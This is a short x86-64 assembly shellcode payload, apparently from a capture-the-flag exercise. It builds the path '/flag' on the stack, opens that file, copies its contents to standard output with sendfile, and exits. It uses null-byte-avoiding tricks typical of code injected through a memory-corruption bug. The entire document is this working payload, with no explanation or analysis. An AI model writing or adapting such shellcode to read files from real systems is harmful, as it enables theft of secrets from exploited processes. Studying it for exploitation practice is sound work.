.global _start
_start:
.intel_syntax noprefix
    mov ebx, 0x67616c66
    shl rbx, 8
    mov bl, 0x2f
    push rbx
    xor rax, rax
    mov al, 2
    mov rdi, rsp
    xor rsi, rsi
    syscall
    xor rdi, rdi
    inc rdi
    mov rsi, rax
    xor rdx, rdx
    xor r10, r10
    add r10w, 0x3e8
    xor rax, rax
    mov al, 40
    syscall
    xor rax, rax
    mov al, 60
    syscall

